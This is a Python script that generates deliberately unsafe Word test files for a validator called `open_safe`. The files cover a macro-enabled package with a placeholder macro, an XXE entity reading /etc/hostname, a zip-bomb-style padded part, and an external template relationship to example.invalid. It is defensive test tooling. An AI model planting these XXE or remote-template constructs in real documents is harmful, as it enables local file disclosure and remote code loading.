"""Builds docx files that `open_safe` must reject. Each one is a minimal package.

Run `python make_unsafe.py` to rewrite `unsafe/*`. The output is reproducible.
"""

import io
import sys
import zipfile
from pathlib import Path

OUT = Path(__file__).parent / "unsafe"
NAMES = ["macro.docm", "xxe.docx", "zipbomb.docx", "external-rel.docx"]

W = "http://schemas.openxmlformats.org/wordprocessingml/2006/main"
REL = "http://schemas.openxmlformats.org/package/2006/relationships"
DOC_TYPE = "application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"
MACRO_TYPE = "application/vnd.ms-word.document.macroEnabled.main+xml"


def _types(main_type: str) -> str:
    return (
        '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
        '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
        '<Default Extension="rels" '
        'ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
        '<Default Extension="xml" ContentType="application/xml"/>'
        f'<Override PartName="/word/document.xml" ContentType="{main_type}"/>'
        "</Types>"
    )


def _document(text: str = "Hello", doctype: str = "") -> str:
    return (
        f'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>{doctype}'
        f'<w:document xmlns:w="{W}"><w:body><w:p><w:r><w:t>{text}</w:t></w:r></w:p></w:body>'
        "</w:document>"
    )


def _root_rels() -> str:
    return (
        f'<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="{REL}">'
        '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/'
        'relationships/officeDocument" Target="word/document.xml"/></Relationships>'
    )


def _doc_rels(extra: str = "") -> str:
    head = f'<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="{REL}">'
    return f"{head}{extra}</Relationships>"


def _zip(parts: dict[str, bytes | str]) -> bytes:
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as z:
        for name, content in parts.items():
            info = zipfile.ZipInfo(name, date_time=(2026, 1, 1, 0, 0, 0))
            info.compress_type = zipfile.ZIP_DEFLATED
            z.writestr(info, content)
    return out.getvalue()


def _package(main_type: str = DOC_TYPE, document: str | None = None, rels: str = "") -> dict:
    return {
        "[Content_Types].xml": _types(main_type),
        "_rels/.rels": _root_rels(),
        "word/document.xml": document or _document(),
        "word/_rels/document.xml.rels": _doc_rels(rels),
    }


def build(name: str) -> bytes:
    if name == "macro.docm":
        parts = _package(main_type=MACRO_TYPE)
        parts["word/vbaProject.bin"] = b"not a real macro"
    elif name == "xxe.docx":
        doctype = '<!DOCTYPE d [<!ENTITY x SYSTEM "file:///etc/hostname">]>'
        parts = _package(document=_document("&x;", doctype))
    elif name == "zipbomb.docx":
        # 5 MB of zeros compresses to a few KB: a ratio far above 100.
        parts = _package()
        parts["word/padding.bin"] = bytes(5_000_000)
    elif name == "external-rel.docx":
        rel = (
            '<Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/'
            'relationships/attachedTemplate" Target="http://example.invalid/t.dotm" '
            'TargetMode="External"/>'
        )
        parts = _package(rels=rel)
    else:
        raise ValueError(name)
    return _zip(parts)


def main() -> None:
    OUT.mkdir(exist_ok=True)
    for name in NAMES:
        (OUT / name).write_bytes(build(name))
        print(f"wrote unsafe/{name}")


if __name__ == "__main__":
    sys.exit(main())
